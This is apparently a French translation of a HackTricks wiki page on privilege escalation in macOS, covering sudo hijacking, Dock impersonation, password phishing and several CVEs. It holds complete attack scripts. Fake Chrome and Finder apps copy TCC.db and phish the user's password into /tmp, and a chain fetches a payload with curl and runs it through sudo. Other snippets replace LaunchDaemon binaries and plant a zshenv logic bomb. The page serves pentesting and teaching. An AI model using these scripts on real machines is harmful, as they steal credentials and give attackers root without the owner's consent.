# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Élévation de privilèges sur macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Élévation de privilèges TCC

Si vous cherchez des informations sur l’élévation de privilèges TCC, consultez :


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Élévation de privilèges sous Linux

De nombreuses techniques d’élévation de privilèges qui affectent Linux ou d’autres systèmes de type Unix s’appliquent également à macOS. Voir :


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interaction de l’utilisateur

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Détournement de sudo

Vous trouverez la [technique originale de détournement de sudo dans l’article sur l’élévation de privilèges sous Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Cependant, macOS **conserve** le **`PATH`** de l’utilisateur lorsqu’il exécute **`sudo`**. Cela signifie qu’une autre façon de mener cette attaque consiste à **détourner d’autres binaires** que la victime exécutera lorsqu’elle **utilisera sudo :**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Notez qu’un utilisateur qui se sert du terminal aura très probablement **installé Homebrew**. Il est donc possible de détourner des binaires dans **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Usurpation d’identité dans le Dock

En recourant à de l’**ingénierie sociale** , vous pourriez **vous faire passer, par exemple, pour Google Chrome** dans le Dock et exécuter en réalité votre propre script :

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Quelques suggestions :

- Vérifiez si Chrome se trouve dans le Dock et, le cas échéant, **supprimez** cette entrée et **ajoutez** la **fausse** **entrée Chrome au même emplacement** dans le tableau du Dock.

<details>
<summary>Script d’usurpation de Chrome dans le Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Quelques suggestions :

- Vous **ne pouvez pas retirer Finder du Dock**. Si vous voulez l’y ajouter, vous pouvez donc placer le faux Finder juste à côté du vrai. Pour cela, vous devez **ajouter l’entrée du faux Finder au début du tableau du Dock**.
- Une autre option consiste à ne pas le placer dans le Dock et à simplement l’ouvrir ; « Finder demande à contrôler Finder » n’a rien de si étrange.
- Une autre option pour **obtenir les privilèges root sans demander** le mot de passe avec une boîte de dialogue horrible consiste à faire réellement demander le mot de passe par Finder pour effectuer une action privilégiée :
  - Demandez à Finder de copier un nouveau fichier **`/etc/pam.d`** **`sudo`** (l’invite demandant le mot de passe indiquera que « Finder veut copier sudo »).
  - Demandez à Finder de copier un nouveau **module d’autorisation** (vous pouvez choisir le nom du fichier afin que l’invite demandant le mot de passe indique que « Finder veut copier Finder.bundle »).

<details>
<summary>Script d’usurpation de Finder dans le Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Hameçonnage de l’invite de mot de passe + réutilisation de sudo

Les logiciels malveillants exploitent fréquemment les interactions de l’utilisateur pour **capturer un mot de passe permettant d’utiliser sudo** et le réutiliser par programmation. Déroulement courant :

1. Identifier l’utilisateur connecté avec `whoami`.
2. **Répéter les demandes de mot de passe** jusqu’à ce que `dscl . -authonly "$user" "$pw"` réussisse.
3. Mettre en cache les identifiants (p. ex. `/tmp/.pass`) et exécuter des actions privilégiées avec `sudo -S` (mot de passe transmis sur stdin).

Exemple de chaîne minimale :

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Le mot de passe volé peut alors être réutilisé pour **effacer la quarantaine de Gatekeeper avec `xattr -c`**, copier des LaunchDaemons ou d’autres fichiers privilégiés et exécuter des étapes supplémentaires sans interaction.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Validation des mots de passe capturés via PAM

Une invite de saisie sécurisée au style natif peut collecter le mot de passe d’un compte candidat et le valider dans le processus via PAM, sans lancer `dscl`, `security` ou `osascript`. Le processus appelant démarre une transaction PAM avec `pam_start`, fournit le mot de passe candidat via un rappel de conversation, appelle `pam_authenticate` et clôt la transaction avec `pam_end`. En cas d’échec de la vérification, le champ de mot de passe peut être réaffiché ; en cas de réussite, le mot de passe est confirmé sans lancer de processus de vérification distinct. L’authentification PAM, à elle seule, n’élève **pas** les privilèges de l’appelant et n’autorise pas les opérations privilégiées.<sup>[[9]](#references)[[10]](#references)</sup>

Si les mots de passe de session et du trousseau sont identiques, le mot de passe capturé peut également être utilisé pour les opérations qui exigent le mot de passe actuel du trousseau ; voir [les contraintes des listes de contrôle d’accès et des listes de partition du trousseau](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Vecteurs spécifiques aux versions récentes de macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>`AuthorizationExecuteWithPrivileges`, obsolète mais toujours utilisable

`AuthorizationExecuteWithPrivileges` est obsolète depuis la version 10.7, mais **fonctionne toujours sous Sonoma/Sequoia**. De nombreux programmes de mise à jour commerciaux invoquent `/usr/libexec/security_authtrampoline` avec un chemin non fiable. Si le binaire cible est modifiable par l’utilisateur, vous pouvez y placer un cheval de Troie et profiter de l’invite légitime :

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Associez cela aux **techniques de déguisement ci-dessus** pour afficher une boîte de dialogue de mot de passe crédible.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Triage des assistants privilégiés / XPC

De nombreuses vulnérabilités d’élévation de privilèges récentes dans des applications macOS tierces suivent le même schéma : un **LaunchDaemon exécuté en tant que root** expose un **service Mach/XPC** depuis **`/Library/PrivilegedHelperTools`**, puis l’assistant soit **ne valide pas le client**, soit le valide **trop tard** (course sur le PID), soit expose une **méthode exécutée en tant que root** qui utilise un **chemin ou script contrôlé par l’utilisateur**. C’est la classe de vulnérabilités à l’origine de nombreuses failles récentes dans les assistants des clients VPN, lanceurs de jeux et programmes de mise à jour.<sup>[[2]](#references)</sup>

Liste de vérification rapide pour le triage :

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Portez une attention particulière aux assistants qui :

- continuent d’accepter des requêtes **après la désinstallation** , car la tâche est restée chargée dans `launchd`
- exécutent des scripts ou lisent leur configuration dans **`/Applications/...`** ou dans d’autres chemins modifiables par des utilisateurs non root
- s’appuyer sur une validation des pairs **fondée sur le PID** ou **uniquement sur l’identifiant de bundle** , qui peut être vulnérable aux conditions de concurrence

Pour plus de détails sur les failles d’autorisation des programmes auxiliaires, consultez [cette page](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Chemins de système de fichiers transmis à un shell root

Un agent privilégié de surveillance des fichiers peut transformer la création d’un fichier ordinaire en exécution de code s’il formate le chemin `srcFile` ou `trgfile` de l’événement dans une commande et l’exécute avec `NSTask` via `/bin/bash -c`. Dans les versions signalées de l’agent macOS Proofpoint ITM, de 4.4.3.148 à 5.0.1, le service FAM exécuté en root faisait cela lorsque OneDrive Known Folder Move (KFM) signalait des changements dans un dossier `~/Documents` ou `~/Desktop` géré. Les guillemets doubles autour du chemin ne le protégeaient **pas** : Bash évalue toujours `$(...)` et les accents graves entre guillemets doubles.<sup>[[11]](#references)</sup>

Pour un test autorisé, confirmez que FAM s’exécute en tant que root et reçoit des événements d’un répertoire géré par OneDrive KFM. Le nom de fichier contrôlé doit contenir littéralement la syntaxe du shell, sans l’exécuter dans le shell qui crée le fichier. Un nom de fichier ne peut pas contenir `/` ; une substitution qui comprend un chemin ne peut donc pas être utilisée comme nom de fichier unique. Vérifiez l’identité effective du service au lieu de la déduire de la propriété d’un fichier témoin.<sup>[[11]](#references)</sup>

**Sonde de nom de fichier non fonctionnelle :** L’exemple ci-dessous ne crée pas le fichier attendu. Le `/` dans la substitution littérale est traité comme un séparateur de chemin, et non comme une partie du nom de fichier ; la lecture finale ne peut donc pas démontrer une exécution en root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

La même erreur de transmission d’un chemin au shell se produisait également lors des vérifications d’étiquettes Microsoft Information Protection (MIP) sur les fichiers `.docx`, `.xlsx` et `.pptx` : `OITMIPLabels.initWithFile:` construisait une commande shell pour `/usr/bin/file`, tandis que `getXMLFromDoc:` en construisait une pour `unzip -p` et `docProps/custom.xml`. Il s’agit d’un **déclencheur alternatif de la même injection**, et non d’un mécanisme d’exploitation distinct ; confirmez que la fonctionnalité de traitement des étiquettes traite effectivement le fichier contrôlé avant de le tester.<sup>[[11]](#references)</sup>

Pour l’analyse binaire, examinez les points d’appel de `NSTask setLaunchPath:` dans l’agent Mach-O ARM64, suivez les utilisations de la chaîne `/bin/bash` et remontez les arguments de `NSString stringWithFormat:` jusqu’aux chemins des événements du système de fichiers ou des documents. Utilisez `fs_usage` pour mettre en corrélation la création de fichiers, la livraison par FileProvider et le traitement par le service. Les méthodes signalées utilisaient le même schéma de lancement du shell ; consultez [l’inspection des applications macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) pour connaître les bases du traçage.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Héritage de l’environnement des scripts PackageKit (CVE-2024-27822)

Jusqu’à ce qu’Apple corrige le problème dans **Sonoma 14.5**, **Ventura 13.6.7** et **Monterey 12.7.5**, les installations lancées par l’utilisateur via **`Installer.app`** / **`PackageKit.framework`** pouvaient exécuter des **scripts PKG en tant que root dans l’environnement de l’utilisateur courant**. Cela signifie qu’un paquet utilisant **`#!/bin/zsh`** chargeait le fichier **`~/.zshenv`** de l’attaquant et l’exécutait en tant que **root** lorsque la victime installait le paquet.<sup>[[3]](#references)</sup>

C’est particulièrement intéressant comme **bombe logique** : il suffit d’obtenir un accès initial au compte de l’utilisateur et de disposer d’un fichier de démarrage de shell modifiable, puis d’attendre que l’utilisateur exécute un installateur vulnérable basé sur **zsh** . Cela ne s’applique généralement **pas** aux déploiements **MDM/Munki** , car ceux-ci s’exécutent dans l’environnement de l’utilisateur root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Pour approfondir les abus propres aux installateurs, consultez également [cette page](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Collision de destination d’installation via `.localized`

Certains installateurs tiers enregistrent un LaunchDaemon exécuté en tant que root, dont l’exécutable est référencé par un chemin fixe dans `/Applications/Target.app`. Si un attaquant peut créer ce bundle en premier avec un **identifiant de bundle différent**, Installer peut conserver le leurre et placer l’application réelle dans `/Applications/Target.localized/Target.app`. Le daemon pointe toujours vers le chemin d’origine. Par conséquent, un exécutable contrôlé par l’attaquant dans le bundle leurre peut ensuite s’exécuter en tant que root.<sup>[[8]](#references)</sup>

Les conditions préalables importantes sont les suivantes :<sup>[[8]](#references)</sup>

1. L’attaquant peut créer ou contrôler le chemin d’application attendu.
2. Le paquet ne supprime pas le bundle en conflit.
3. La tâche privilégiée utilise un chemin codé en dur à l’intérieur de ce bundle.
4. L’utilisateur ou un processus MDM installe le paquet et enregistre la tâche.

Recherchez les bundles déplacés, puis examinez les cibles des LaunchDaemons à l’aide de la boucle d’énumération de la section suivante :<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Un installateur plus sûr détermine l’emplacement final du bundle et place les exécutables privilégiés dans un emplacement appartenant à root, tel que `/Library/PrivilegedHelperTools`. Il doit également vérifier la propriété et la signature du code avant d’enregistrer ou de démarrer la tâche.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Détournement d’une cible de LaunchDaemon modifiable

Un fichier plist de LaunchDaemon peut appartenir à root, alors que son entrée `Program` ou sa première entrée `ProgramArguments` pointe vers un répertoire modifiable par l’utilisateur. Vérifiez le **chemin complet**, et pas seulement les droits d’exécution du fichier. Si le répertoire parent est modifiable, un attaquant peut renommer un exécutable appartenant à root et créer un remplacement au même emplacement. Le remplacement s’exécute en tant que root au prochain démarrage de la tâche. Un redémarrage ou un redémarrage normal du service suffit. L’attaquant n’a pas besoin d’autorisation pour exécuter `launchctl bootstrap` dans le domaine système.<sup>[[7]](#references)</sup>

Énumérez d’abord chaque cible et son parent immédiat :<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Si le fichier ou son parent est accessible en écriture, conservez le binaire d’origine et remplacez le chemin par une charge utile exécutable. Attendez ensuite que le démon déjà chargé redémarre.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Course sur le pointeur d’identifiants SMR de XNU (CVE-2025-24118)

Le chemin vulnérable `kauth_cred_proc_update` mettait à jour `proc_ro.p_ucred` à l’aide de l’API non atomique `zalloc_ro_mut`, tandis que les lecteurs SMR chargeaient le pointeur sans verrou. Le déclencheur public utilise un binaire setgid spécialement préparé. Un thread bascule entre ses identifiants de groupe réel et effectif, tandis qu’un autre thread invoque à répétition un appel système tel que `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Considérez cela comme un **primitif de course**, et non comme un exploit root prêt à l’emploi. La preuve de concept publiée démontre un pointeur d’identifiants déchiré. Elle se termine souvent par un kernel panic. Le chercheur n’a reproduit la corruption que sur Intel et n’a pas fourni de contrôle déterministe de l’objet d’identifiants obtenu. Apple a remplacé la mise à jour par un échange atomique de pointeur dans macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Contournement de SIP via l’Assistant migration (« Migraine », CVE-2023-32369)

Même si vous disposez déjà des droits root, SIP bloque toujours les écritures dans les emplacements système. La faille **Migraine** exploite le droit de l’Assistant migration `com.apple.rootless.install.heritable` pour lancer un processus enfant qui hérite du contournement de SIP et écrase des chemins protégés (p. ex. `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> La chaîne :

1. Obtenez les droits root sur un système en fonctionnement.
2. Déclenchez `systemmigrationd` avec un état forgé afin d’exécuter un binaire contrôlé par l’attaquant.
3. Utilisez le droit hérité pour modifier les fichiers protégés par SIP, de façon à maintenir la persistance même après un redémarrage.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Dissimulation d’expressions NSPredicate/XPC (classe de failles CVE-2023-23530/23531)

Plusieurs démons Apple acceptent des objets **NSPredicate** via XPC et ne valident que le champ `expressionType`, qui est contrôlé par l’attaquant. En créant un prédicat qui évalue des sélecteurs arbitraires, vous pouvez obtenir une **exécution de code dans des services XPC root/système** (p. ex. `coreduetd`, `contextstored`). Combiné à une évasion initiale du bac à sable d’une app, cela permet une **élévation de privilèges sans demande de confirmation à l’utilisateur**. Recherchez les points de terminaison XPC qui désérialisent des prédicats et ne disposent pas d’un visiteur robuste.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Élévation de privilèges root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - contournement de TCC et élévation de privilèges via mount_apfs

**N’importe quel utilisateur** (même sans privilèges) peut créer et monter un instantané Time Machine avec `-o noowners` et **accéder à TOUS les fichiers** de cet instantané, en contournant les vérifications de propriété sur le volume actif. Le seul privilège nécessaire est que l’application utilisée (comme `Terminal`) dispose de l’**accès complet au disque** (`kTCCServiceSystemPolicyAllfiles`).

Les commandes et l’explication complète se trouvent sur la page consacrée aux contournements de TCC :

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Informations sensibles

Cela peut être utile pour élever des privilèges :


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Pentest Partners - 2025, l’année des voleurs d’informations](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165 : élévation de privilèges locale dans AWS Client VPN pour macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822 : élévation de privilèges dans PackageKit de macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE : CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Contournement de SIP « Migraine » de Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - Une nouvelle catégorie de vulnérabilités d’élévation de privilèges sur macOS et iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Détournement de LaunchDaemon : élévation de privilèges et persistance via des autorisations de dossier non sécurisées](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [Élévation de privilèges locale sur macOS via le répertoire .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer : un logiciel malveillant macOS qui se fait passer pour une application de gestion du presse-papiers](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync à la loupe](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - injection de commande root macOS dans Proofpoint ITM via FAM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
